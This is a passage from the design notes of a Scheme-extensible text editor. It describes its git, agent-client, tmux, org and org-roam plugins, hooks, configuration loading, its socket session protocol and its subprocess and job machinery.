echoed through the shell — a command line has a length limit and a buffer does
not, and `printf '%s'` with a megabyte of quoted text is how that limit gets
discovered in production.

Four things follow:

**There is still a built-in fallback**, because an editor that cannot compare
two buffers in a bare container is worse than a slow one. That path is the LCS
already in `merge.scm`, written for three-way disk reloads; what that walk does
not produce is *both* sides' ranges — a three-way merge only needs the base's —
so it is redone over the same matrix. It is O(n·m), so `ediff-line-limit`
applies **to it alone**: applying the limit when a real diff is available would
refuse work that takes milliseconds. Measured here, 4000 lines a side: one
second built-in, 8 ms through `diff` (42 ms wall against a 34 ms baseline).
20 000 lines a side is 31 ms through `diff` and would need gigabytes built-in.

**Both paths are held to producing the same hunks** by a test that runs them
against each other. `diff` is the reference implementation, so a range
converted wrongly shows up as a test failure rather than as a corrupted copy.
That is not a claim they must agree on *everything* — where several shortest
edit scripts exist either may pick a different one — so the test names the
cases it checks rather than asserting a property.

**Both windows move together.** A side-by-side diff whose two halves are
looking at different parts of their files is not showing you a comparison.

**Copying is an ordinary transaction**, so undo, the change stream, and every
other client's view work without this knowing they exist. It edits the
**buffer**, not the file — saving is still yours. The hunk list is then
*recomputed* rather than patched, because a copy can merge two neighbouring
hunks into none, and guessing at that is how a diff view starts lying.

### magit, as string work

`60-magit.scm` finishes the git surface `git.scm` started, and it is worth
describing because of how little it needed. The stock module had status,
staging by file, unstaging, refresh, and blame. What it lacked was everything
you actually open a git UI for: seeing the diff, staging **part** of a change,
writing a commit message, and reading the log.

None of that needed a native primitive, a git library, or a plumbing command.
`git diff` prints a unified diff; splitting that into per-file headers and hunks
is a dozen lines of string work. Staging one hunk is that file's header lines
plus that one hunk, fed to `git apply --cached` on stdin. Unstaging is the same
patch applied `--reverse` against the index. Committing is `git commit -F -`
with the message piped in. The pipe idiom is the clipboard's:
`printf '%s' <quoted> | …` through `core-capture`, with the command string fixed
in the plugin and only *data* quoted into it, so no path or message a repository
contains can become shell.

The editor's actual job is the one it already does everywhere else — map a
**cursor line** back to the thing it names. Each hunk is recorded as
`(first-line line-count patch)`: where it sits in the rendered buffer, and the
self-contained patch that stages it. That is the whole mechanism.

Three decisions in it are not obvious:

**Everything between `diff --git` and the first `@@` is the header.** Taking the
whole run rather than naming the lines means index lines, mode changes, rename
markers, and header shapes this parser has never seen still apply cleanly.

**A diff knows what may be done to it.** The view is tagged `unstaged`,
`staged`, or `commit`; `s` and `u` are meaningful on the first two and refused
on the third, because a hunk of a commit that already happened is history, not
an index. A test asserts a `git show` diff parses to zero stageable hunks.

**The commit message is an ordinary buffer, not a prompt.** That makes it
multi-line, editable, undoable, and yankable-into like any other text — at the
cost of the one thing a prompt gives free, a submit key. Hence a `git-leader`
mode: `space g` from normal, `ctrl-g` from insert, then `RET` commits and `k`
cancels. Cancelling **keeps the draft**; only a successful commit empties the
buffer, because changing your mind about what to stage must not cost the
writing.

| where | keys |
|---|---|
| `space g` (or `ctrl-g` in insert) | `s` status, `d` unstaged diff, `D` staged diff, `l` log, `c` commit, `RET` finish commit, `k` cancel commit |
| `git-status` | `s`/`u` stage/unstage file, `g` refresh, `d`/`D` diff, `c` commit, `l` log, `q` leave |
| `git-diff` | `s`/`u` stage/unstage hunk, `n`/`p` hunk, `j`/`k` line, `g` refresh, `q` leave |
| `git-log` | `j`/`k` line, `RET` show the commit, `q` leave |

The invariant the suite holds is the one that separates this from `git add`: a
file edited in two places ten lines apart produces two hunks, and staging the
one under the cursor leaves the other in the working tree.

### An agent client, as a plugin

`70-acp.scm` speaks the [Agent Client Protocol](https://agentclientprotocol.com):
JSON-RPC 2.0 over a subprocess's stdio, which is the LSP client wearing
different clothes. Three things differ, and only three: messages are
**newline-delimited** rather than `Content-Length` framed, the agent *asks the
editor for things* rather than only answering, and the interesting traffic is
streamed notifications rather than request/response pairs.

None of that needed the core, and it did not need the image either — it is a
plugin. `core-spawn-process` already gives a long-lived child with a writable
stdin whose output arrives on the `job-output` hook; framing is a line split;
JSON is `json.scm`; the conversation is an ordinary buffer written through an
ordinary transaction, so it participates in history, the change stream, and
viewer updates, and can be searched and yanked from like any other text. It
uses `core-spawn-process` directly rather than `spawn-process` for the same
reason `lsp-frame.scm` does: an agent session runs for an hour, and the raw
bytes must not also accumulate in `*jobs*`.

Two decisions give it its shape.

**Reads are served from buffers, not from disk.** An agent asking for a file
gets what *you* are looking at, unsaved edits included. That is the entire
reason to run an agent inside an editor rather than beside it in a terminal;
serving from disk would make this a worse CLI. Serving a read also *opens* the
file, because the core has no read primitive separate from a buffer — and it
should not: a file the agent has looked at becoming one you can look at too is
the behaviour you want.

**Writes become proposals, never writes.** `fs/write_text_file` does not touch
the file and does not touch the buffer's text. It opens the file, reduces the
whole-file replacement to the changed span, and creates a **proposal branch** —
inert ghost text you accept with `space a a` or reject with `space a r`. An
agent cannot change your buffer, only ask to.

That closed a hole rather than adding a feature. The proposal machinery had
existed since the first phase-2 milestone, reachable from MCP and from agent
capabilities and **from nothing a person could press**: there was no binding
for `accept-proposals` or `reject-proposals` anywhere in the image. A proposal
model no human can answer is a model that does nothing. `space a a` / `space a
r` are part of this plugin because this is what produced the first proposals a
user would actually see.

The reduction is prefix/suffix trimming, not a line differ: one edit spanning
the changed middle. That is coarse — a change at the top and the bottom of a
file yields one span covering everything between — but it is *correct*, which a
line differ guessing at alignment is not. Both boundaries are pulled back onto
a character boundary, because s7 strings are byte strings and an edit whose
ends fall inside a UTF-8 sequence renders as mojibake and corrupts the file the
moment it is accepted. `test.sh` holds exactly that case: `xéy` → `xèy`, where
the differing byte is the *second* of the two-byte sequence, so a naive prefix
stops in the middle of a character.

Permission requests are answered by policy — `acp-permission` is `ask`, `allow`
or `deny`. `ask` puts the agent's own option list into the ordinary picker,
which is why the reply can be sent from a callback minutes later: nothing
blocks, and the connection is not waiting on a Scheme stack.

| key | does |
|---|---|
| `space a s` | start an agent (a picker when more than one is registered) |
| `space a p` / `space a RET` | prompt the running agent |
| `space a t` | show the transcript |
| `space a a` / `space a r` | accept / reject the pending proposals |
| `space a q` | stop the agent |

Register one from your init file — `acp-register-agent` is trusted, like
registering a language server or a clipboard provider:

```scheme
(acp-register-agent "claude" "claude-code-acp")
```

Confinement is unaffected by any of this. `capability-environment` sweeps the
rootlet **at the moment it is called**, so procedures a plugin defined after
the image loaded are denied to confined profiles exactly like the stock ones. A
plugin cannot widen an agent's authority by existing.

`acp-test.sh` runs the whole loop against `fake-acp.py`, a deterministic peer
in the shape of `fake-lsp.py`: handshake, a streamed reply, a file read served
from the buffer, a permission request, and a write. It asserts the write
arrives as a proposal with the buffer's text *unchanged*, that the proposal is
one edit over the changed span, that accepting is what applies it, and that a
denied permission ends the turn with no proposal at all. It needs a live
session rather than the batch host, because every one of those messages
arrives from the event loop while the prompt request is still open.

### A terminal, by not writing one

The expensive way to put a shell in an editor is to implement a terminal: a pty
in the core, then a state machine for cursor addressing, scroll regions,
alternate screens, SGR, and the twenty years of xterm behaviour every real
program assumes. That is a lot of native code to own forever, and somebody else
has already written it better.

tmux is that somebody, and `tmux -C` is the door. **Control mode** turns tmux
into a server you speak a line protocol to over stdio — the same transport as
ACP and LSP, which is why this is a plugin and not a subsystem:

```
%begin <time> <n> <flags>     a command's reply starts
...lines...                   the reply
%end <time> <n> <flags>       and ends
%output %0 <escaped bytes>    a pane produced output
```

The thing that keeps the emulator out is `capture-pane -p`, which hands back
the pane's **rendered** screen as plain text. So the loop is: tmux says a pane
produced output, we ask for the screen, we put the screen in a buffer. Not one
escape sequence is interpreted on this side — a test asserts the buffer
contains none. iTerm2's tmux integration is the same idea.

This was the third newline-framed protocol client, so the framing moved into
`jobs.scm` as `spawn-line-process` and the ACP plugin now uses it too — twenty
lines of duplicated buffering gone, with the ACP suite as the check.

**What the protocol does not tell you**, and a real tmux does: a client
attaching gets a `%begin/%end` block of tmux's *own*, before it has asked
anything. The first version queued the pane query's continuation at spawn time,
so that empty block consumed it and the pane id was never learned — a blank
view and no error. Nothing is sent now until `%session-changed` reports the
attach is done, and a block arriving with an empty queue is discarded rather
than matched to whatever comes next. That is exactly why `tmux-test.sh` drives
real tmux instead of a fake peer: a fake would have implemented my reading of
the protocol, which was wrong.

Captures are **coalesced** to at most one in flight. Output arrives in bursts —
a build prints thousands of lines — and asking for the screen once per burst
rather than once per line is the difference between a view and a load
generator. A burst arriving while a capture is out sets the flag again, so the
state that gets skipped is never the last one.

Two things are deliberate rather than incidental. The session is **named** and
attached with `-A`, so restarting the editor reattaches instead of creating a
second one; without that a crash-restart loop leaves a drift of detached
sessions nobody will ever look at. And detaching kills **our client only** — the
server, the shells, and whatever they are running carry on. A tmux server
outliving its client is the feature, and it is the exact opposite of the
lifecycle worry an agent creates.

What you get is a **view** of a terminal, not a terminal buffer with editor
semantics: scrollback, selection and the cursor belong to tmux. Copying out
works because the screen is ordinary buffer text; editing it does nothing,
because the pane is the truth and the next capture overwrites it. Every key
goes to the pane, so leaving needs a key the pane will never want — `ctrl-]`,
the telnet convention, which leaves `escape` available to whatever is running
inside.

### org mode

`80-org.scm` is the plugin folding was built for. Almost all of it is string
work over lines — org's file format is deliberately the kind of thing you can
parse in an afternoon — but collapsing a subtree needs the viewer to paint less
than it was given, and until `scm/folds.scm` existed there was no way to say
that at all.

Structure is **re-derived from the text** every time it is needed rather than
maintained as an index. An outline parse is one pass over the lines, org files
are small, and an incremental index would be a cache to invalidate in exchange
for nothing measurable.

What *is* kept is the set of collapsed headings — and how they are kept is the
one interesting decision here. A collapsed heading is remembered as **(offset,
heading text)**, not as an offset. Text inserted above a fold moves every
offset below it, and a stale offset that happens to land on a *different*
heading would fold the wrong subtree silently. Carrying the heading line and
requiring it to still match turns that into "the fold vanished", which you can
see and undo with one key. A test inserts a line at the top of the file and
asserts the fold below it is dropped rather than relocated.

Recomputing runs from `buffer-changed`, but only when something is actually
folded. Otherwise an outline parse would run on every keystroke in a large
file, which is the exact cost the movement rewrite existed to remove; a fully
expanded org file being typed into pays one alist lookup per key.

A `.org` buffer is detected by its **file extension**, not its filetype.
Filetypes exist only where a tree-sitter grammar is registered, so a `.org`
file reports `""` — the same trap that once made trim-on-save eat Markdown hard
breaks.

| key | does |
|---|---|
| `tab` (normal mode) | fold or unfold the subtree under the cursor |
| `space m c` / `o` / `i` / `s` | cycle · overview · contents · show all |
| `space m t` | cycle the TODO keyword on this heading |
| `space m n` / `p` / `u` | next · previous · parent heading |
| `space m a` | the agenda |

The agenda is the listing pattern the status buffer, ibuffer and dired already
use — render rows, own a mode, map the cursor line back to the thing it names —
with the one difference that its rows come from several files. Reading a file
means opening it, because the core has no read primitive separate from a
buffer; the same conclusion the agent client reached. It lists what is *left*:
`org-done-keywords` says which keywords mean finished, and finished items are
off the list unless `org-agenda-show-done` is on. Visiting a heading **unfolds
whatever hid it**, because arriving at a line that is not painted is the same
as not arriving.

`tab` is bound in normal mode, where it was free, because cycling is what tab
*means* in an outline. The command refuses politely outside an org buffer
rather than being bound conditionally: a keymap that changes under you is worse
than a message. The org leader is `space m` rather than the obvious `space o`,
which the stock image already gives to the jump picker — a plugin's `map-key`
silently replaces whatever was there, which is exactly what a config should be
able to do and exactly what you do not want to do by accident.

`config-test.sh` drives folding through the whole stack: a real `editor`-profile
client, the shipped configuration, `:edit` to open the file and then `space m
c`, and the actual viewer painting actual rows. It also captures a roam note
the same way — `space r c`, a typed title, and a file that has to actually
appear on disk with an id drawer and a title in it. Two things the batch suite
cannot reach live there. Batch code runs trusted, so it never shows that a
confined client can reach a *plugin's* commands — dispatch goes through
`handle-key`, and reachability from a profile is a different question from
whether the command works. And fold ranges are only useful if the viewer paints
fewer rows for them, which nothing short of rendering can show.

### org-roam, without a database

Emacs's org-roam keeps a SQLite index, and the index is most of what the
package is: nodes, links, and the queries over them. There is no SQLite here
and adding one would be the wrong trade. A personal note collection is a few
hundred small files and reading all of them is milliseconds; what a database
buys is **not being re-read**, so `90-org-roam.scm` buys that directly with a
per-file cache keyed on mtime. A scan re-parses only what changed, which for
the common case — you edited one note — is one file. There is no schema to
migrate and nothing that can be stale against the text, because the files *are*
the record and the cache is only an optimisation over reading them.

A node is a file **or a heading** carrying an `:ID:` property. Both, because
org-roam v2 has both and a vault written in Emacs will contain both; a reader
that only understood file nodes would silently lose half of some people's
graphs. Nothing here invents a format — `[[id:…][title]]` links and
`:PROPERTIES:` drawers are what Emacs writes, so a vault is readable by both.

Reading uses Scheme's own file ports rather than opening buffers. The agent
client and the agenda both open files *because* they want you to be able to
look at what was read; an index wants no such thing, and opening a thousand
buffers to build one would be absurd.

| key | does |
|---|---|
| `space r f` | find a note by title (fuzzy) |
| `space r i` | insert a link to a note at the cursor |
| `space r c` | capture: choose a template, prompt for a title, create the note |
| `space r RET` | follow the link under the cursor |
| `space r b` | backlinks — what points *here* |
| `space r I` | give this file, or this heading, an id |
| `space r s` | re-read the whole vault |
| `space r d` / `D` | today's daily note · choose one, newest first |
| `space r [` / `]` | the previous · next daily note that exists |

Four things in it are decisions rather than defaults:

**mtime has one-second granularity**, so a file written twice within a second
can carry a timestamp the cache already knows. That is not hypothetical — it is
exactly what happens when you create a note and give it an id one keystroke
later, and the first version of this served the index from before the id
existed. The editor's own writes are therefore invalidated *explicitly* from
`buffer-saved`; mtime covers foreign edits, and `space r s` covers the rest.

**The node at the cursor is parsed from the buffer, not looked up in the
index.** It reflects edits you have not saved — the same reason the agent
client serves reads from buffers — and it is correct at exactly the moment the
index is not: right after adding an id, before anything has been written.

**A link is found within its own line.** A link cannot span one, and scanning
the buffer for the nearest bracket would happily match a link three paragraphs
away.

**The clock is the one thing this image's Scheme cannot read.** A note's
filename carries a timestamp so a vault sorts chronologically, so the timestamp
comes from `date` — one subprocess per note *created*, never on a read path,
with a counter as the fallback. Ids are UUID-*like* rather than real UUIDs: an
org id is just a string, and what matters is that Emacs and this editor agree
on it and that it does not collide.

Links accumulate reversed and are reversed once at the end, rather than being
appended per line. Appending would copy every link found so far on every line
of every file — quadratic in exactly the place a vault gets large, and the same
shape as the `join` bug the render path had.

`90-` rather than `85-`: it builds on `80-org.scm` (`org-headline-at-cursor` is
how `space r I` knows which heading to give an id to), and plugins load in name
order. That ordering is the whole dependency mechanism, and this is the first
place it carries weight.

### Capture templates, and dailies as one of them

A template is a **filename pattern and a body pattern** over one field set,
substituted with `${name}`: `title`, `slug`, `id`, `timestamp`, `date`, `time`,
`weekday`. Emacs's capture templates are a small language of their own — `%<%Y>`
time formats, `%?` for where point lands, capture into an existing heading —
and most of that generality exists because Emacs capture predates org-roam and
had to serve everything. What people actually configure is the filename, the
header, and where the cursor ends up.

```scheme
(org-roam-register-template "book" "books/${slug}.org"
  ":PROPERTIES:\n:ID:       ${id}\n:END:\n#+title: ${title}\n#+filetags: :book:\n\n* Notes\n")
```

Registering is trusted, like registering a clipboard provider or a language
server — a template writes files. A filename pattern may name a subdirectory
and the directory is created; there is no mkdir in the image's Scheme, and
inventing a primitive for a once-per-note action would be the wrong trade. An
unknown field expands to **nothing** rather than raising: a typo in a config
file should give you a note with a gap in it, not an editor that refuses to
capture.

One `date` call produces every clock field at once, because three calls for one
note could straddle a second boundary and disagree with each other about what
day it is.

**Dailies are a template, not a feature.** `91-org-roam-dailies.scm` registers
one whose filename is `${dailies}/${date}.org`, and everything else follows
from a property capture already had: capturing onto a path that **already
exists opens it** rather than overwriting. That is what makes pressing `space r
d` twice on the same day idempotent, and overwriting a note because its name
collided would be the worst bug this file could have. An existing note also
keeps *its* id — returning the freshly generated one would be a lie about a
file the call did not write, and the id is what a caller links to.

Two decisions in the dailies plugin are worth naming.

**Walking is over the notes that exist, not over the calendar.** "Yesterday" as
date arithmetic needs a date library or GNU `date -d`, and neither is worth
depending on for a question you never actually ask: browsing a journal means
going to the previous *entry*, not to a day that may well be empty. `[` and `]`
step through what is there, and the walk starts from the daily you are looking
at — or from today when you are not, so the first `[` lands on the most recent
entry rather than the oldest.

**The daily template is registered without being offered.** Its filename is the
date, so a title typed at the capture prompt would be silently discarded, and a
prompt whose answer goes nowhere is worse than one key fewer. `space r d`
reaches it instead. `org-roam-templates` is what capture offers;
`org-roam-template-names` is everything registered.

The plugin adds `${dailies}` to the field set by **redefining**
`org-roam-fields`, which is the ordinary extension mechanism here — dispatch is
late-bound, and `reload-config` re-reads `90-` before `91-`, so the wrap is
applied to a fresh base each time rather than stacking on the previous wrap.
That last part is the kind of thing advice-style extension usually gets wrong.

### Hooks are declared

Attaching to a hook that does not exist used to be **accepted and then never
called**. An extension registering a plausible-sounding `buffer-saved` handler
got no error and no behaviour — the worst way for an extension point to fail,
because there is nothing to debug and no reason to suspect the editor rather
than your own code. Hooks are now declared with `define-hook`, `add-hook`
refuses an unknown name and lists the known ones, and `hook-names` /
`hook-documentation` make the set discoverable the same way commands and
signatures already are.

The set was also nearly empty of the things extensions actually want. Alongside
`client-connected`, `client-disconnected`, `job-output`, `mode-set`,
`option-set` and `request-complete` there is now a buffer lifecycle:

| hook | receives |
|---|---|
| `buffer-opened` | buffer name, path — fired *after* the filetype is inferred, so a handler can act on the language |
| `buffer-saved` | buffer name, path — where format-on-save belongs |
| `buffer-changed` | buffer name, new version |
| `before-quit` | nothing; **any handler returning `#f` cancels the quit** |

`before-quit` can veto because that is what makes it worth having: an extension
holding unflushed state needs to say "not yet", not merely be told afterwards.
`quit!` skips it deliberately — it is the escape hatch, and an escape hatch a
plugin can veto is not one.

`buffer-changed` is announced by comparing the buffer **version**, not by
wiring a call into each edit path. Text can move through transactions, undo,
redo, a job appending, a proposal being accepted, or a reload, and a future
route would silently miss a hook wired site by site — the same class of bug the
declaration requirement exists to stop. Guarding on the version makes calling
it twice harmless, so it is called eagerly where changes are known *and* at the
end of every request as a catch-all: nothing is missed, and nothing fires
twice. Opening a buffer records its version rather than announcing it, since
arriving is not changing.

### User configuration

An editor whose extension language *is* the editor is only extensible in
practice if a user can customize it without editing the shipped image. The
bootstrap therefore reads a user init file last — after every stock module and
signature — and that file is ordinary trusted Scheme. Because dispatch is
late-bound, it can define commands, bind keys, set options, register language
servers, or **redefine anything the stock modules defined**; the test suite
proves an init file overriding the stock `delete` changes what the `d` key does.

The path resolves from `$KMACS_INIT`, else `$XDG_CONFIG_HOME/kmacs/init.scm`,
else `$HOME/.config/kmacs/init.scm`. Setting `KMACS_INIT` to the empty string
disables configuration outright, which is how the test suite stays hermetic
against a developer's real init file. A broken init must never stop the editor
from starting, so the load is error-contained and reports through the ordinary
message surface: the user gets a working editor plus a visible complaint rather
than a dead one. Loading is trusted host policy — `load` and `getenv` are denied
to confined profiles, so a readonly or editor agent cannot pull in code this way.

Because a module that raises part-way through would otherwise leave the host
running against a half-built image, the image sets a readiness sentinel once
every stock module has loaded and the host refuses to start without it.
`s7_load` only reports whether the file could be *opened*, so before this a
load-time error surfaced much later and far less clearly — as a crash rather
than a diagnostic.

### Living outside the repository

Nothing about a configuration needs to be inside this checkout. Three pieces
make that work, and they were built for other reasons:

**The image is relocatable.** `*kmacs-runtime*` is derived from the directory of
the image path given on the command line, and every stock module is loaded
relative to it. So `kmacs-core /opt/kmacs/kmacs.scm` runs from any working
directory, and installing is copying `bin/kmacs-core` and the `kmacs.scm` +
`scm/` pair somewhere.

**Configuration is already elsewhere by default.** `$XDG_CONFIG_HOME/kmacs/` or
`~/.config/kmacs/`, with `plugins/` beside `init.scm`. The `config/` directory
in this repository is not privileged — it is a worked example you point
`KMACS_INIT` at, which is exactly what the test suite does.

```sh
~/.config/kmacs/
  init.scm
  plugins/
    10-mine.scm            a one-file plugin
    30-org-extras/         a plugin from somewhere else, cloned in place
      init.scm
      queries.scm
```

**A plugin can be more than one file.** This is the piece that was missing, and
it was missing in a way that looked like it worked: `load` resolves against the
editor's *working directory*, which is wherever the user happened to start it,
so a plugin loading its own helper found it only by accident. A plugin is
therefore either a `.scm` file or a **directory containing `init.scm`**, and
during a load `*plugin-directory*` is the loading file's own directory with
`load-beside` resolving against it — the same trick the image plays on itself
with `*kmacs-runtime*` and `kmacs-load`.

```scheme
(load-beside "queries.scm")     ; beside this file, wherever this file is
```

Both forms sort together by the name in the directory rather than by the path
loaded, so `30-foo.scm` and `30-foo/` order identically and converting one into
the other does not silently reorder loading. A directory *without* an
`init.scm` is not a plugin, so a `queries/` subdirectory or a README is skipped
rather than guessed at. The binding is unwound on the way out even when a load
raises, or a plugin that failed half way would leave the next one resolving
`load-beside` against its directory.

Two failures a plugin can cause were found by building a deliberately hostile
plugin directory — a symlink loop, an `init.scm` that is a directory, a dangling
symlink, a path traversal, and a file that loads itself.

**A load cycle used to hang the editor at startup, with nothing printed.** `load`
has no idea it has seen a file before, so `(load-beside "init.scm")` from
`init.scm` never returns. That is the worst shape a failure can take: the editor
never comes up, so there is nowhere for a message to appear and nothing to read.
Two guards now, because they catch different things — an exact-path check gives
the message a plugin author actually needs, and a depth limit catches a ring
spelled with `..` that the path comparison would miss.

**And `dynamic-wind` was not enough to unwind the bookkeeping.** A
`dynamic-wind` *inside a file being `load`ed* left the outer one's after-thunk
unrun, so a plugin that called `load-beside` leaked its directory to whatever
loaded next — the following plugin resolved `load-beside` against the previous
plugin's directory. Explicit save/catch/restore has no such subtlety, and the
failure is re-raised with its own type and detail.

Installing a third-party plugin is therefore `git clone` into `plugins/`, and
uninstalling is `rm -rf`. There is no manifest, no dependency resolution and no
package registry, which is the whole intent: numeric prefixes order plugins
against each other, and anything more is a distribution problem rather than an
editor one. A single-file plugin kept in a checkout elsewhere also works as a
symlink, since resolution follows it.

`load-beside` is trusted like the rest of loading. It is a new name in the
rootlet, and the capability sweep runs at call time, so a confined profile is
denied it without anything being added to a deny list.

## Session protocol

The same executable can host one persistent Scheme image and a shared set of
named buffers for several clients over a Unix socket:

```sh
phase2/bin/kmacs-core --server phase2/kmacs.scm "initial text" /tmp/kmacs.sock
phase2/kmacs-client.py --client human /tmp/kmacs.sock '(core-current-client)'
phase2/kmacs-client.py /tmp/kmacs.sock '(core-stop)'
```

Every connection must first send `HELLO <byte-length>\n<client-name>`; only
then may it send `EVAL <byte-length>\n<payload>`. Replies are
`OK <byte-length>\n<payload>` on success or
`ERR <byte-length>\n<payload>` when Scheme evaluation raises, with a 16 MiB
request ceiling. The error boundary is implemented in the live Scheme image;
an uncaught request error is contained and the session continues serving later
requests. Framing is byte based, accepts fragmented socket reads, and does not
confuse newlines inside a Scheme expression with message boundaries. Client
names are validated, unique among live connections, and immutable for the
connection lifetime. Scheme sees
the request identity through `core-current-client`, maintains the live roster,
and receives connect/disconnect hooks. Up to 32 clients share the same event
loop and live image. The end-to-end test rejects evaluation before identity,
rejects duplicate identity, defines a command through one connection, invokes
it through another, edits with the bound identity as author, and observes the
authored transaction through the first.

An identified client may opt into `WATCH <byte-length>\nversion`. After a
transaction advances the buffer version, the event loop broadcasts
`EVENT <byte-length>\n<version>` to every subscriber. Events are opt-in, so MCP
and simple request/response clients never receive unsolicited frames.
Non-text rendered-state changes, such as a disk warning message, also emit an
event carrying the unchanged current version. Viewers repaint; incremental
consumers query the change stream and correctly find no text transaction.
Buffer-wide state continues to wake every watcher of that buffer. Client-local
state uses a separate targeted pending bit: modes, private messages, picker
movement, and completion movement wake only their owning client, even when two
viewers share the buffer. Async callbacks may target the captured identity
without depending on whichever buffer happened to be active when output
arrived. Session-wide state uses the same pending mechanism across every live
client: roster presence and ownerless async notices repaint viewers even when
they are on different buffers. The event regression proves both targeted and
all-client delivery, including roster repaints when a third client joins and
leaves. Disconnect hooks run on HUP/read-zero paths, so the loop flushes their
pending view marks after every client-processing pass rather than only after an
evaluation frame. Startup-only dirty marks are cleared before accepting clients because
their first render already contains the complete initialized state.

## Asynchronous jobs

`spawn-job` starts `/bin/sh -c` with stdout and stderr merged into a nonblocking
pipe. The pipe is polled beside session sockets in the one native event loop;
there is no worker loop and no synchronous wait on the request path. Native
code delivers byte chunks and final status to Scheme's `job-output`, where
`jobs.scm` accumulates ordered output and runs the late-bound `job-output` hook.
`job-state` returns `(output done? status)`.

`spawn-line-job` is the Scheme continuation layer over those raw chunks. It
retains an incomplete tail per job, emits each newline-terminated record once,
and flushes a final unterminated line at completion. Handlers are ordinary
late-bound Scheme procedures retained by the job registry. Their errors are
contained and surfaced as editor messages rather than unwinding through the C
event loop. Chunk framing and continuation policy therefore remain outside the
native process mechanism.

`spawn-buffer-job` is the first comint-style consumer. It creates a named
append-only buffer and uses the line continuation to commit each output record
as a normal transaction authored by `process`. Consequently output participates
in immutable history, the content-bearing change stream, per-buffer versioning,
and viewer updates without a process-specific display path.

The event loop checks its transaction serial around job output and completion
callbacks as well as client evaluations. If Scheme callbacks edit a buffer,
subscribed clients viewing that buffer receive a version event. Several commits
from one native chunk may coalesce into the latest version notification; the
change stream contains every transaction, so consumers lose no edits.

Process creation is native resource authority and remains trusted-only. Both
signed procedures are Tier A, so they are absent from MCP tool schemas, and
the capability complement sweep denies them to readonly and editor profiles.
The async test starts a command that outputs, sleeps, and outputs again; a
second client evaluates `42` before completion, then the test observes the
ordered result and exit status zero. It deliberately divides `partial` across
two native reads, verifies `first`, `partial`, and the unterminated `last` are
delivered exactly once, then proves a failing line handler is contained and a
later client still receives a response. The confinement test proves a readonly
attempt cannot spawn a filesystem side effect. A persistent watcher then sees
two process-authored versions arrive in an output buffer and verifies both the
final text and exact incremental deltas.

This is a local transport bootstrap, not the final remote protocol. The Unix
socket is forced to owner-only mode `0600`, and every accepted connection must
present OS peer credentials whose user ID matches the server's effective user
ID before it may send a claimed client identity. The capability map then binds
that identity to its confined profile. Encrypted and authenticated remote
transport remains separate work. The typed tool-schema projection proven in
Phase 1 sits above this framing next.
Frame payloads are capped at 16 MiB, partial headers at 63 bytes, and total
per-client buffered input at one maximum frame plus one header. Malformed peers
lose only their own connection; a regression test proves another client keeps
using the session afterward.

#### Bidirectional transport

`spawn-job` is stdout-only with stderr merged in, which suits fire-and-forget
commands but cannot carry a request/response protocol. `spawn-process` adds the
missing half: a long-lived child with a **writable stdin** (`job-write`) and a
**clean stdout** (stderr is left inherited so a server's logs stay visible
without corrupting the byte stream), plus `job-kill` to terminate one process.
Output arrives on the very same `job-output` path as `spawn-job`, so a Scheme
framing layer consumes it exactly as `spawn-line-job` consumes lines. This is
the transport substrate the LSP client will sit on (see
[`lsp-plan.md`](lsp-plan.md)); the three procedures are Tier-A trusted like the
other spawn primitives, absent from MCP schemas and denied to confined
profiles. The async test spawns `cat`, writes a line, reads the identical line
back off the event loop, and kills the process — proving the round trip with no
protocol server involved. `SIGPIPE` is ignored process-wide so a server dying
mid-write cannot fell the editor.
Process stdin is nonblocking and backed by a bounded 16 MiB ordered queue per
job. The poll loop drains queued bytes only when the pipe is writable, so a
language server applying backpressure cannot freeze unrelated editor clients;
the async regression holds a 1 MiB write behind an unread pipe and proves a
second client still evaluates immediately.

### Synchronous capture and the git extension

`core-capture` runs a shell command under a deadline and returns
`(exit-code merged-output)`. Because it blocks the event loop, an unbounded
command would freeze every client of a session, so it is capped (ten seconds by
default, overridable per call) and an overrun is reported as status 124 — the
convention `timeout(1)` uses — with whatever output arrived first. The child
leads its own **process group** and the group is killed, since a shell forks
its own children and killing only the shell would leave the timed-out work
running. Unlike `spawn-job` it blocks the event loop for
the duration, so it is a user-action-band mechanism for short commands, not a
substitute for the async pipe. Process authority stays native and trusted: the
allowlist-complement sweep denies `core-capture` to every confined profile, so
an extension procedure that uses it does not silently grant ambient shell to
readonly or editor agents.

`git.scm` is the first consumer and the first migration to earn a new native
primitive. Every git decision is Scheme policy: `git-current-branch`,
`git-status-entries`, and `git-status-text` capture and parse porcelain output,
and `git-status` renders a named `*git-status*` buffer through a normal
transaction, so its content participates in history, the change stream, and
viewer updates. The buffer enters a `git-status` mode whose keymap navigates by
line and maps the cursor's line back to a status entry: `s` stages, `u`
unstages, `g` refreshes, `w` opens the worktree picker, and `q` leaves. The
reads are signed read authority and
reach readonly agents and MCP; `git-status` is edit authority because it opens
a buffer and changes mode. Confinement holds through the granted-procedure
boundary — a readonly client reads status because its granted procedure runs
`core-capture` as the real rootlet procedure, yet the same client can neither
open the edit-authority buffer nor name `core-capture` to run arbitrary shell.
The core itself stays VCS-agnostic (DESIGN §9.5).

`test.sh` launches the batch host inside a throwaway repository, opens the
status buffer, navigates two lines to the first entry, stages it through the
`s` key, and verifies the porcelain code flips from ` M` to `M `. A second case
proves a readonly profile reads the entries but is denied both `git-status` and
`core-capture`.

Diff viewing, hunk-level staging, commit, and log live in the shipped
`60-magit.scm` plugin rather than here — they are string work over the same
`core-capture` pipe and needed nothing from the image, which is the clearest
evidence available that the extension surface is load-bearing. See
[magit, as string work](#magit-as-string-work).

`git-worktrees.scm` extends that surface without putting repository policy in
the core. It parses `git worktree list --porcelain`, including detached and
locked records, and joins each canonical worktree path to structured workspace
advertisements. Choosing a running worktree uses the ordinary context-saving
`workspace-switch`; choosing an inactive one delegates its metadata to a
trusted host provider. `git-worktree-create` shell-quotes the explicit path and
branch, runs `git worktree add`, then delegates launch through the same provider.
Tests inject both Git and host providers, so discovery, activation, and command
construction remain deterministic and do not create real worktrees.

### Language server client

The LSP client (DESIGN §6) is migrating in layers, each a separate Scheme
module so the core learns nothing about the protocol (full scoping in
[`lsp-plan.md`](lsp-plan.md)). The transport is `spawn-process`; `lsp-frame.scm`
cuts `Content-Length` frames off its stdout; `json.scm` parses payloads; and
`lsp-position.scm` maps between LSP `(line, character)` and byte offsets under
the negotiated utf-8/utf-16 encoding. Over those, `lsp.scm` owns the protocol
state machine: the `initialize`/`initialized` handshake with position-encoding
negotiation, request/response correlation through stored continuations,
`didOpen`, incremental `didChange`, and a per-uri diagnostics store. Multiple
roots may each run an instance for one filetype; buffer-local requests use the
longest matching root. Server→client requests expose trusted Scheme-configured
`workspace/configuration`, report each connection's workspace folder,
